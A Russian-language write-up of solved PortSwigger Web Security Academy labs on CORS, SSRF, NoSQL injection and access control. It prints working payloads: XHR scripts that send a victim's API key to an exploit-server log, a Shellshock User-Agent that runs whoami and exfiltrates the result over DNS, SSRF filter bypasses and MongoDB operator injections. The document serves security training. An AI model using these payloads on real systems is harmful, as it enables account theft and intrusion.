- **Статус**: Решена в `report2` (13.11.2026).
- **Суть уязвимости и цель**: политика CORS эндпоинта `/accountDetails` отклоняет сторонние домены, но добавляет в белый список `Origin: null`. Запросы из изолированного `<iframe sandbox>` отправляются браузером с `Origin: null`.
- **Решение и Payload**:
  - Наблюдаемые стенды: в `[434]` сначала подставлялся `0aa900c203171be380a30269019900b8`, далее в `[435-436]` (`part_2.md:3122, 3157-3171`) подтверждены актуальный стенд `0a9000a1049ef07280451250008b00bc.web-security-academy.net` и Exploit Server `exploit-0af900950485786d8022028401dd0075.exploit-server.net`.
  - Проверка в Burp: запрос `GET /accountDetails` с `Origin: null` возвращает `Access-Control-Allow-Origin: null` и `Access-Control-Allow-Credentials: true`.
  - Финальный HTML/JS для `Body` Exploit Server (`part_2.md:3161-3171`):
```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>
    var req = new XMLHttpRequest();
    req.onload = function() {
        location = 'https://exploit-0af900950485786d8022028401dd0075.exploit-server.net/log?key=' + encodeURIComponent(this.responseText);
    };
    req.open('GET', 'https://0a9000a1049ef07280451250008b00bc.web-security-academy.net/accountDetails', true);
    req.withCredentials = true;
    req.send();
</script>"></iframe>
```
  - Наблюдаемый результат: после `Store` и `Deliver exploit to victim` ключ администратора получен из `Access log` (`/log?key=...`) и сдан, статус `LAB Solved` на `report2/image43.png`.
- **Источники**: `ЮнусовАВ_report2.docx` (`[p252-p255]`), `report2/image43.png`, `scratch/252c7dc1_parts/part_2.md` (`lines 2978-3185`).

### 8.3 CORS с доверием к незащищённым протоколам
- **Официальное название**: `CORS vulnerability with trusted insecure protocols` (`[PRACTITIONER]`)
- **URL**: `https://portswigger.net/web-security/cors/lab-breaking-https-attack`
- **Статус**: Зафиксирована в `report2` (13.11.2026) как решенная (`report2/image44.png`, прогресс `report2/image45.png` 22/53/6), затем 06.12.2026 оказалась в статусе `Not solved` и повторно решена 06-07.12.2026 с обходом Chrome 158 HTTPS-First в платной зоне `report3` / `report3_paid`.
- **Суть уязвимости и цель**: основной сайт по HTTPS отдает API-ключ на `/accountDetails` и доверяет в CORS всем поддоменам, включая работающие по незащищенному `http://` (`Origin: http://stock.<lab-id>.web-security-academy.net`). На поддомене `http://stock.<lab-id>.web-security-academy.net/` параметр `productId` отражается без экранирования в теле ответа (даже при `400 Bad Request`). Цель - выполнить через этот XSS кросс-доменный XHR с `withCredentials = true` к `/accountDetails` и переслать API-ключ администратора на Exploit Server.
- **Решение и Payload**:
  - **Ноябрьская попытка (`part_2.md:3186-3479`, 13.11.2026)**:
    - Инстанс `0afe00eb04cd652080bea868003300b9.web-security-academy.net`, Exploit Server `exploit-0a7e001d045f652280d0a7c301250023.exploit-server.net`.
    - Прямой редирект из `part_2.md:3470-3473` с параметрами `?productId=6<script>...&storeId=3`. В `report2/image44.png` сохранена светлая шапка `LAB Solved`.
  - **Декабрьское решение против Chrome 158 (`part_4.md`, `ag_c5746126`, `codex_2026-12-06_*`, `ag_85df8745`, 06-07.12.2026)**:
    1. На стенде `0a2c002604645424806c030100fd00bf` (`exploit-0ac500970418546980100266018900ed`) тест на себе в YaBrowser возвращал ключ `wiener`, но бот `Mozilla/5.0 (Victim) ... Chrome/158.0.0.0` загружал `/exploit/` и не переходил на `/log` из-за режима HTTPS-First в новом Chrome, принудительно обновляющего `http://stock...` до `https://` без валидного сертификата.
    2. На новом стенде `0a8800c1038eb8da810a34e2001500cc.web-security-academy.net` (`exploit-0a4900290341b85381e33372011100dc.exploit-server.net`) в Burp (`ag_c5746126:677-704`) проверен запрос к `stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net`:
       `GET /?productId=4%3Cscript%3Evar%20req=new%20XMLHttpRequest();req.onload=function()%7Blocation=%22https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?key=%22%2BencodeURIComponent(this.responseText);%7D;req.open(%22GET%22,%22https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails%22,true);req.withCredentials=true;req.send();%3C/script%3E&storeId=1`
       Ответ `HTTP/2 400 Bad Request` (`Content-Type: text/html; charset=utf-8`) содержал `<h4>ERROR</h4>Invalid product ID: 4<script>...</script>`, подтвердив отражение JS в HTML и необходимость кодировать `+` как `%2B` (иначе сервер заменял `+` на пробел) и экранировать `</script>`.
    3. Финальный рабочий код Exploit Server (`ag_85df8745_lab_8_3_report.md` и `part_4.md:3619-3664`), обходящий HTTPS-First через `window.open`, переключение истории вкладки (`/exploit?p`, `/exploit?x`), перезапись ответа `/exploit` в `302 Found` с `Cache-Control: no-store` и возврат через `w.history.back()`:
    - Поле `Head`:
```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Cache-Control: no-store
```
    - Поле `Body`:
```html
<script>
var LAB = '0a8800c1038eb8da810a34e2001500cc.web-security-academy.net';
var EXP = 'https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net';
var N = String.fromCharCode(10);

var xss = "<script>var r=new XMLHttpRequest();r.onload=function(){location='" + EXP + "/log?key=' + encodeURIComponent(this.responseText)};r.open('get','https://" + LAB + "/accountDetails',true);r.withCredentials=true;r.send()<\/script>";
var S = 'http://stock.' + LAB + '/?productId=4' + encodeURIComponent(xss) + '&storeId=1';

function wait(c, f) {
    var t = setInterval(function() {
        try {
            if (c()) { clearInterval(t); f(); }
        } catch (e) {}
    }, 100);
}

if (!window.opener && location.search === '') {
    var w = window.open(S);
    setTimeout(function() {
        w.location = '/exploit?p';
        wait(function() { return w.location.search == '?p' && w.document.readyState == 'complete' }, function() {
            w.location = '/exploit?x';
            wait(function() { return w.location.search == '?x' && w.document.readyState == 'complete' }, function() {
                var body = 'urlIsHttps=on&responseFile=/exploit&formAction=STORE&responseBody=x&responseHead=' + encodeURIComponent('HTTP/1.1 302 Found' + N + 'Location: ' + S + N + 'Cache-Control: no-store');
                fetch('/', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                    body: body
                }).then(function() {
                    setTimeout(function() { w.history.back(); }, 300);
                });
            });
        });
    }, 3000);
}
</script>
```
  - Наблюдаемый результат: при `history.back()` браузер Chrome 158 жертвы получил `302 Found` и загрузил `http://stock...` по чистому HTTP, XSS выполнил запрос к `/accountDetails` и слил API-ключ администратора в `/log?key=...`. Статус `LAB Solved` подтвержден на `report3_paid/image32.png` и локальном скрине `Screenshot 2026-12-07 013448.png`.
  - *Примечание из `ag_85df8745`*: в конец файла `ЮнусовАВ_report3.docx` при верстке попал посторонний технический текст про запуск `Hermes` и `docker start`, при этом в `report3_paid/image33.png` отображен финальный прогресс 39% (35/64 Apprentice, 66/175 Practitioner, 8/40 Expert = 109).
- **Источники**: `ЮнусовАВ_report2.docx` (`[p258-p260]`), `report2/image44.png`, `report2/image45.png`, `ЮнусовАВ_report3.docx` (`[p192-p194]`), `ЮнусовАВ_report3_с_платными.docx` (`[p63, p201-p203]`), `report3_paid/image32.png`, `Screenshot 2026-12-07 013448.png`, `exported_chats/ag_85df8745_lab_8_3_report.md`, `exported_chats/ag_c5746126_cors_xss_debug.md`, `exported_chats/codex_2026-12-06_01a24c69_cors_8_3.md`, `exported_chats/codex_2026-12-06_01a24c6e_cors_daybreak.md`, `exported_chats/codex_2026-12-06_01a24c6e_cors_daybreak2.md`, `scratch/252c7dc1_parts/part_2.md` (`lines 3186-3479`), `scratch/252c7dc1_parts/part_4.md` (`lines 1703-3672`).

---

## Блок 9. Подделка запросов на стороне сервера (SSRF)

Раздел курса: `https://portswigger.net/web-security/ssrf` (7 лабораторных работ: 2 Apprentice, 3 Practitioner, 2 Expert).

### 9.1 SSRF к локальному серверу
- **Официальное название и сложность:** `Basic SSRF against the local server` (`[APPRENTICE]`)
- **URL:** https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-localhost
- **Статус:** Решена в `report3` / `report3_paid` (`18.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Механизм проверки остатков принимает URL в параметре `stockApi` и выполняет HTTP-запрос от имени сервера, обходя сетевые ограничения прямого доступа к `/admin`. Цель - прочитать панель администратора через `http://localhost/admin` и удалить `carlos`.
- **Решение и точный Payload:**
  1. Точка входа: `POST /product/stock` (`part_2.md` `[453]`).
  2. Проверка панели администратора: `stockApi=http://localhost/admin`.
  3. Удаление пользователя:
     ```text
     stockApi=http://localhost/admin/delete?username=carlos
     ```
  4. Наблюдаемый результат (`report3_paid/image2.png`): `Congratulations, you solved the lab!`, статус `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p37-p39]`), `report3_paid/image2.png`, `part_2.md` (`[453]`).

### 9.2 SSRF к другому серверу
- **Официальное название и сложность:** `Basic SSRF against another back-end system` (`[APPRENTICE]`)
- **URL:** https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-backend-system
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Админ-панель размещена во внутренней подсети `192.168.0.X` на порту `8080`. Перебор через бесплатный Burp Intruder занимает несколько минут, поэтому в ходе работы был применен многопоточный Python-скрипт на 10 потоков (`part_2.md` `[465]`) с проверкой ответа `200 OK` по диапазону `1..255`. Цель - найти живой внутренний хост и удалить `carlos`.
- **Решение и точный Payload:**
  1. Точка входа: `POST /product/stock`, параметр `stockApi`.
  2. Перебор диапазона:
     ```text
     stockApi=http://192.168.0.<1..255>:8080/admin
     ```
     Живой хост определялся по статусу `HTTP 200 OK` (остальные возвращали `500`/таймаут).
  3. Удаление пользователя на найденном внутреннем IP:
     ```text
     stockApi=http://192.168.0.<FOUND_IP>:8080/admin/delete?username=carlos
     ```
  4. Наблюдаемый результат (`report3_paid/image3.png`): `Congratulations, you solved the lab!`, статус `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p40-p42]`), `report3_paid/image3.png`, `part_2.md` (`[454]-[467]`).

### 9.3 SSRF с фильтром на основе списка запретов
- **Официальное название и сложность:** `SSRF with blacklist-based input filter` (`[PRACTITIONER]`)
- **URL:** https://portswigger.net/web-security/ssrf/lab-ssrf-with-blacklist-filter
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Приложение блокирует строки `127.0.0.1`, `localhost` и `/admin`. Сокращенная запись петлевого IPv4 (`127.1`) и двойное URL-кодирование первого символа пути (`%2561dmin`) проходят фильтр до декодирования на внутреннем обработчике. Цель - удалить `carlos`.
- **Решение и точный Payload:**
  1. Точка входа: `POST /product/stock` (`part_2.md` `[469]`).
  2. Отправленный параметр:
     ```text
     stockApi=http://127.1/%2561dmin/delete?username=carlos
     ```
  3. Наблюдаемый результат (`report3_paid/image4.png`): статус `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p43-p45]`), `report3_paid/image4.png`, `part_2.md` (`[468]-[469]`).

### 9.4 SSRF с фильтром на основе списка разрешений
- **Официальное название и сложность:** `SSRF with whitelist-based input filter` (`[EXPERT]`)
- **URL:** https://portswigger.net/web-security/ssrf/lab-ssrf-with-whitelist-filter
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Валидатор разрешает обращения только к домену `stock.weliketoshop.net`. Расхождение между проверкой строки в валидаторе и разбором URI в HTTP-клиенте при использовании `@` (userInfo) и двойного URL-кодирования символа `#` (`%2523`) позволяет направить фактический запрос к `localhost`. Цель - удалить `carlos`.
- **Решение и точный Payload:**
  1. Точка входа: `POST /product/stock` (`part_2.md` `[471]`).
  2. Отправленный параметр:
     ```text
     stockApi=http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos
     ```
  3. Наблюдаемый результат (`report3_paid/image5.png`): статус `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p46-p48]`), `report3_paid/image5.png`, `part_2.md` (`[470]-[471]`).

### 9.5 SSRF при открытом перенаправлении
- **Официальное название и сложность:** `SSRF with filter bypass via open redirection vulnerability` (`[PRACTITIONER]`)
- **URL:** https://portswigger.net/web-security/ssrf/lab-ssrf-filter-bypass-via-open-redirection
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Параметр `stockApi` принимает только локальные относительные пути, но эндпоинт переключения товаров `/product/nextProduct?path=...` содержит открытое перенаправление, а серверный клиент проверки остатков следует по `302`-редиректам на внутренний IP `192.168.0.12:8080`. Цель - удалить `carlos`.
- **Решение и точный Payload:**
  1. Точка входа: `POST /product/stock` через редирект `/product/nextProduct` (`part_2.md` `[473]`).
  2. Отправленный параметр:
     ```text
     stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos
     ```
  3. Наблюдаемый результат (`report3_paid/image6.png`): бэкенд перешел по внутреннему редиректу и удалил `carlos`, статус `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p49-p51]`), `report3_paid/image6.png`, `part_2.md` (`[472]-[473]`).

### 9.6 Слепой SSRF с обнаружением вне основного канала
- **Официальное название и сложность:** `Blind SSRF with out-of-band detection` (`[PRACTITIONER]`)
- **URL:** https://portswigger.net/web-security/ssrf/blind/lab-out-of-band-detection
- **Статус:** Пропущена в `report3` (пометка `Платно` из-за отсутствия Burp Collaborator), решена в платной зоне `report3_paid` (`06.12.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Фоновая аналитика страницы товара загружает URL из HTTP-заголовка `Referer`, при этом сторонние OAST-сервисы блокируются фаерволом стенда. Цель - инициировать запрос от сервера приложения к домену Burp Collaborator.
- **Решение и точный Payload:**
  1. В Burp Repeater перехвачен запрос карточки товара `GET /product?productId=1` (`part_4.md` `[818]`).
  2. Заголовок `Referer` заменен на адрес сервера Burp Collaborator:
     ```http
     Referer: http://<COLLABORATOR_SUBDOMAIN>.oastify.com
     ```
  3. Наблюдаемый результат (`report3_paid/image30.png`): в Collaborator через `Poll now` зафиксированы входящие DNS и HTTP обращения от приложения, баннер `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p52-p53]`, `[p124-p126]`), `ЮнусовАВ_report3_с_платными.docx` (`[p42, p133-p135]`), `report3_paid/image30.png`, `part_2.md` (`[474]-[481]`), `part_4.md` (`[817]-[824]`).

### 9.7 Слепой SSRF и Shellshock
- **Официальное название и сложность:** `Blind SSRF with Shellshock exploitation` (`[EXPERT]`)
- **URL:** https://portswigger.net/web-security/ssrf/blind/lab-shellshock-exploitation
- **Статус:** Пропущена в основном разделе `report3` ("9.7 платно хуятно"), решена в платной зоне `report3_paid` (`06.12.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Аналитика запрашивает URL из заголовка `Referer` и пересылает заголовок `User-Agent` на внутренний веб-сервер в подсети `192.168.0.X:8080`, работающий на уязвимом к Shellshock обработчике Bash CGI. Цель - выполнить `whoami`, получить имя ОС-пользователя через DNS-обращение к Burp Collaborator и отправить его через `Submit solution`.
- **Решение и точный Payload:**
  1. На стенде `0adb006103ed66fb80d95e4a00fe00c0.web-security-academy.net` с кукой `session=9qhDLNtChaxjwtyLuIz8uWSPUU198d7R` и доменом Collaborator `648cwimgypqcffn2o0kidqcdt4zvnqbf.oastify.com` (`part_4.md` `[825]`) запрос `GET /product?productId=1` отправлен в Burp Intruder (`Sniper`).
  2. Заданы заголовки (с перебором последнего октета `1..255` в `Referer` и очисткой опции перезаписи `Host`):
     ```http
     GET /product?productId=1 HTTP/2
     Host: 0adb006103ed66fb80d95e4a00fe00c0.web-security-academy.net
     Cookie: session=9qhDLNtChaxjwtyLuIz8uWSPUU198d7R
     User-Agent: () { :;}; /usr/bin/nslookup $(whoami).648cwimgypqcffn2o0kidqcdt4zvnqbf.oastify.com
     Referer: http://192.168.0.<1..255>:8080
     ```
  3. Наблюдаемый результат (`part_4.md` `[825]` строка `2120`): в `2026-Dec-06 15:39:36.731 UTC` с адреса `34.242.153.248:59331` Collaborator получил DNS A-запрос для поддомена:
     ```text
     peter-7pH6MB.648cwimgypqcffn2o0kidqcdt4zvnqbf.oastify.com
     ```
  4. Значение `peter-7pH6MB` отправлено в `Submit solution`, подтверждено `report3_paid/image31.png` (`LAB Solved`).
- **Источники:** `ЮнусовАВ_report3.docx` (`[p54]`, `[p127-p129]`), `ЮнусовАВ_report3_с_платными.docx` (`[p43, p136-p138]`), `report3_paid/image31.png`, `part_2.md` (`[476]-[481]`), `part_4.md` (`[825]-[839]`).

---

## Блок 10. NoSQL-инъекции (NoSQL injection)

Раздел курса: `https://portswigger.net/web-security/nosql-injection` (4 лабораторных работы: 2 Apprentice, 2 Practitioner).

### 10.1 Обнаружение NoSQL-инъекции
- **Официальное название и сложность:** `Detecting NoSQL injection` (`[APPRENTICE]`)
- **URL:** https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-detection
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Фильтр категорий подставляет значение URL-параметра `category` в строковое JavaScript-выражение выборки MongoDB без экранирования. При подстановке одиночной кавычки возникает `HTTP 500` с синтаксической ошибкой JS. Цель - вывести скрытые (невыпущенные) товары.
- **Решение и точный Payload:**
  1. Проверка ошибки: `GET /filter?category=Gifts'` вернула статус `500`.
  2. Рабочий запрос с логическим ИЛИ (`part_2.md` `[483]`):
     ```http
     GET /filter?category=Gifts'%7c%7c1%7c%7c' HTTP/2
     ```
  3. Наблюдаемый результат (`report3_paid/image7.png`): база вернула все товары, включая скрытые, баннер `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p55-p57]`), `report3_paid/image7.png`, `part_2.md` (`[482]-[483]`).

### 10.2 Инъекция операторов NoSQL и обход аутентификации
- **Официальное название и сложность:** `Exploiting NoSQL operator injection to bypass authentication` (`[APPRENTICE]`)
- **URL:** https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-bypass-authentication
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Эндпоинт `POST /login` передает JSON-тело запроса в MongoDB без проверки скалярного типа полей, позволяя использовать операторы `$regex` и `$ne`. Точное имя администратора в базе начинается с `admin` (вариант `administrator` не сработал). Цель - войти под администратором.
- **Решение и точный Payload:**
  1. Тело запроса `POST /login` (`part_2.md` `[487]`):
     ```json
     {
         "username": {
             "$regex": "admin.*"
         },
         "password": {
             "$ne": ""
         }
     }
     ```
  2. Полученную в ответе (`302 Found` / `Set-Cookie: session=...`) админскую сессию открыли в браузере через `Show response in browser` в Burp Repeater.
  3. Наблюдаемый результат (`report3_paid/image8.png`): статус `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p58-p60]`), `report3_paid/image8.png`, `part_2.md` (`[484]-[489]`).

### 10.3 Извлечение данных через NoSQL-инъекцию
- **Официальное название и сложность:** `Exploiting NoSQL injection to extract data` (`[PRACTITIONER]`)
- **URL:** https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-extract-data
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Эндпоинт `/user/lookup?user=...` уязвим к инъекции в предложении `$where` MongoDB: присутствие `"administrator"` в ответе служит булевым оракулом для определения длины пароля (`this.password.length`) и каждого символа (`this.password[i]`). Цель - извлечь пароль `administrator` и войти.
- **Решение и точный Payload:**
  1. Использовался локальный Python-скрипт с сессионной cookie пользователя `wiener:peter` (`part_2.md` `[491]`):
     - определение длины: `administrator' && this.password.length == {l} || 'a'=='b`
     - посимвольный перебор (`a-z`): `administrator' && this.password[{i}]=='{char}' || 'a'=='b`
  2. С извлеченным паролем выполнен вход под `administrator`.
  3. Наблюдаемый результат (`report3_paid/image9.png`): баннер `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p61-p63]`), `report3_paid/image9.png`, `part_2.md` (`[490]-[491]`).

### 10.4 Извлечение неизвестных полей через инъекцию операторов
- **Официальное название и сложность:** `Exploiting NoSQL operator injection to extract unknown fields` (`[PRACTITIONER]`)
- **URL:** https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-extract-unknown-fields
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** При запросе сброса пароля на `/forgot-password` в MongoDB-документ пользователя `carlos` записывается токен под случайным неизвестным ключом. При попытке входа в `POST /login` передача оператора `$where` вместе с `"password": {"$ne": "invalid"}` позволяет по ответу `"Account locked"` сначала определить имя скрытого ключа через `Object.keys(this)[4]`, а затем посимвольно вытянуть значение токена. Цель - сбросить пароль `carlos` и войти.
- **Решение и точный Payload:**
  1. На стенде `0a9100ac0390c7d080f56ceb00de00fa.web-security-academy.net` через форму `/forgot-password` сгенерирован токен для `carlos`.
  2. Скриптом из `part_2.md` (`[493]`, `[501]`) определено скрытое имя поля длиной 9 символов: `Object.keys(this)[4]` -> **`newPwdTkn`** (в первой попытке получено временное значение токена `441d5edcb420134e`, которое протухло/сбилось повторным кликом Submit).
  3. Финальным скриптом Python Script.py (`$where: f"this.newPwdTkn[{i}] == '{c}'"`, 16 символов, `a-zA-Z0-9`) получен свежий токен и сформирована ссылка `/forgot-password?newPwdTkn=<token>`.
  4. Задан новый пароль и выполнен вход под `carlos`. Наблюдаемый результат (`report3_paid/image10.png`): баннер `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p64-p66]`), `report3_paid/image10.png`, Python Script.py, `part_2.md` (`[492]-[506]`).

---

## Блок 11. Уязвимости контроля доступа (Access control)

Раздел курса: `https://portswigger.net/web-security/access-control` (13 лабораторных работ: 9 Apprentice, 4 Practitioner).

### 11.1 Незащищённые функции администратора
- **Официальное название и сложность:** `Unprotected admin functionality` (`[APPRENTICE]`)
- **URL:** https://portswigger.net/web-security/access-control/lab-unprotected-admin-functionality
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Административная панель не требует авторизации и раскрыта в файле `/robots.txt` через директиву `Disallow: /administrator-panel`. Цель - открыть панель и удалить `carlos`.
- **Решение и точный Payload:**
  1. Запрошен `GET /robots.txt` (`part_2.md` `[508]`) -> найдена строка `Disallow: /administrator-panel`.
  2. Выполнен переход `GET /administrator-panel` и удаление `GET /administrator-panel/delete?username=carlos`.
  3. Наблюдаемый результат (`report3_paid/image11.png`): `User deleted successfully!`, статус `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p67-p69]`), `report3_paid/image11.png`, `part_2.md` (`[507]-[508]`).

### 11.2 Незащищённые функции администратора с непредсказуемым URL
- **Официальное название и сложность:** `Unprotected admin functionality with unpredictable URL` (`[APPRENTICE]`)
- **URL:** https://portswigger.net/web-security/access-control/lab-unprotected-admin-functionality-with-unpredictable-url
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Скрытый адрес административной панели размещен прямо в клиентском `<script>` на главной странице (`adminPanelTag.setAttribute('href', ...)`), при этом сервер не проверяет права доступа к самому маршруту. Цель - найти путь в HTML и удалить `carlos`.
- **Решение и точный Payload:**
  1. На стенде `0a1d009304a136448371378c00d000da.web-security-academy.net` (`part_2.md` `[511]-[512]`) в исходном HTML найден путь `/admin-uiruo0`.
  2. Выполнен прямой переход `/admin-uiruo0` и удаление `carlos` (`/admin-uiruo0/delete?username=carlos`).
  3. Наблюдаемый результат (`report3_paid/image12.png`): баннер `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p70-p72]`), `report3_paid/image12.png`, `part_2.md` (`[509]-[512]`).

### 11.3 Роль пользователя в параметре запроса
- **Официальное название и сложность:** `User role controlled by request parameter` (`[APPRENTICE]`)
- **URL:** https://portswigger.net/web-security/access-control/lab-user-role-controlled-by-request-parameter
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** После входа под `wiener:peter` приложение выставляет клиентскую cookie `Admin=false` и доверяет ей на сервере при доступе к `/admin`. Цель - подменить cookie и удалить `carlos`.
- **Решение и точный Payload:**
  1. В DevTools -> Application -> Cookies на домене стенда `0a5b0...` (`report3_paid/image13.png`, `part_3.md` `[514]`) значение cookie `Admin` изменено с `false` на `true`.
  2. Открыт `/admin` и удален `carlos`.
  3. Наблюдаемый результат (`report3_paid/image13.png`): `User deleted successfully!`, статус `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p73-p75]`), `report3_paid/image13.png`, `part_3.md` (`[513]-[514]`).

### 11.4 Изменение роли через профиль пользователя
- **Официальное название и сложность:** `User role can be modified in user profile` (`[APPRENTICE]`)
- **URL:** https://portswigger.net/web-security/access-control/lab-user-role-can-be-modified-in-user-profile
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Уязвимость массового назначения (Mass Assignment) при смене почты (`POST /my-account/change-email`): сервер возвращает в JSON поле `"roleid": 1` и позволяет перезаписать его из тела запроса (`roleid: 2`). Цель - повысить права `wiener` и удалить `carlos`.
- **Решение и точный Payload:**
  1. Залогинились под `wiener:peter`, перехватили `POST /my-account/change-email` (`part_3.md` `[516]`).
  2. Передано JSON-тело:
     ```json
     {
         "email": "test@test.com",
         "roleid": 2
     }
     ```
  3. После ответа с `"roleid": 2` открыт `/admin` и удален `carlos`.
  4. Наблюдаемый результат (`report3_paid/image14.png`): баннер `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p76-p78]`), `report3_paid/image14.png`, `part_3.md` (`[515]-[516]`).

### 11.5 Контроль доступа на основе URL
- **Официальное название и сложность:** `URL-based access control can be circumvented` (`[PRACTITIONER]`)
- **URL:** https://portswigger.net/web-security/access-control/lab-url-based-access-control-can-be-circumvented
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Фронтенд блокирует внешний путь `/admin`, но бэкенд-фреймворк обрабатывает заголовок `X-Original-URL`, переопределяя маршрут после прохождения фронтенда. Цель - удалить `carlos`.
- **Решение и точный Payload:**
  1. На стенде `0a33005203298b92841fa95f0030006a.web-security-academy.net` (`part_3.md` `[523]-[524]`) отправлен запрос на корень сайта с заголовком переопределения:
     ```http
     GET /?username=carlos HTTP/1.1
     Host: 0a33005203298b92841fa95f0030006a.web-security-academy.net
     X-Original-URL: /admin/delete
     ```
  2. Наблюдаемый результат (`report3_paid/image15.png`): баннер `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p79-p81]`), `report3_paid/image15.png`, `part_3.md` (`[521]-[524]`).

### 11.6 Контроль доступа на основе метода запроса
- **Официальное название и сложность:** `Method-based access control can be circumvented` (`[PRACTITIONER]`)
- **URL:** https://portswigger.net/web-security/access-control/lab-method-based-access-control-can-be-circumvented
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Проверка административных прав на `/admin-roles` настроена только для метода `POST`, но приложение продолжает обрабатывать те же параметры через `GET`. Цель - повысить права `wiener` до администратора.
- **Решение и точный Payload:**
  1. Изучен админский запрос `POST /admin-roles` под `administrator:admin`, затем выполнен вход под `wiener:peter` на стенде `0a92000904a2b06f828970f900c0009d.web-security-academy.net` (`part_3.md` `[527]-[528]`).
  2. Через `Change request method` в Repeater отправлен GET с сессией `wiener`:
     ```http
     GET /admin-roles?username=wiener&action=upgrade HTTP/2
     Host: 0a92000904a2b06f828970f900c0009d.web-security-academy.net
     Cookie: session=T030zFbMs0jxXhMIceQqdiX4QLtaKR7e
     ```
  3. Наблюдаемый результат (`report3_paid/image16.png`): статус `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p82-p84]`), `report3_paid/image16.png`, `part_3.md` (`[525]-[528]`).

### 11.7 Идентификатор пользователя в параметре запроса
- **Официальное название и сложность:** `User ID controlled by request parameter` (`[APPRENTICE]`)
- **URL:** https://portswigger.net/web-security/access-control/lab-user-id-controlled-by-request-parameter
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Страница `/my-account?id=...` отображает профиль пользователя по значению query-параметра `id` без сверки с авторизованной сессией (горизонтальный IDOR). Цель - получить API-ключ `carlos`.
- **Решение и точный Payload:**
  1. Выполнена авторизация под `wiener:peter` (`part_3.md` `[530]`).
  2. Открыт URL `/my-account?id=carlos`.
  3. Наблюдаемый результат (`report3_paid/image17.png`): API-ключ `carlos` отправлен через `Submit solution`, баннер `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p85-p87]`), `report3_paid/image17.png`, `part_3.md` (`[529]-[530]`).

### 11.8 Непредсказуемый идентификатор пользователя в параметре
- **Официальное название и сложность:** `User ID controlled by request parameter, with unpredictable user IDs` (`[APPRENTICE]`)
- **URL:** https://portswigger.net/web-security/access-control/lab-user-id-controlled-by-request-parameter-with-unpredictable-user-ids
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** В параметре `/my-account?id=<GUID>` вместо имени используется GUID, однако эти же GUID раскрываются в ссылках на авторов статей блога (`/blogs?userId=<GUID>`). Цель - найти GUID `carlos` в блоге и забрать его API-ключ.
- **Решение и точный Payload:**
  1. В блоге найден пост от `carlos` и извлечен его GUID из ссылки `/blogs?userId=<CARLOS_GUID>` (`part_3.md` `[532]`).
  2. Под сессией `wiener` открыт `/my-account?id=<CARLOS_GUID>`, скопирован API-ключ и отправлен через `Submit solution`.
  3. Наблюдаемый результат (`report3_paid/image18.png`): статус `LAB Solved`.
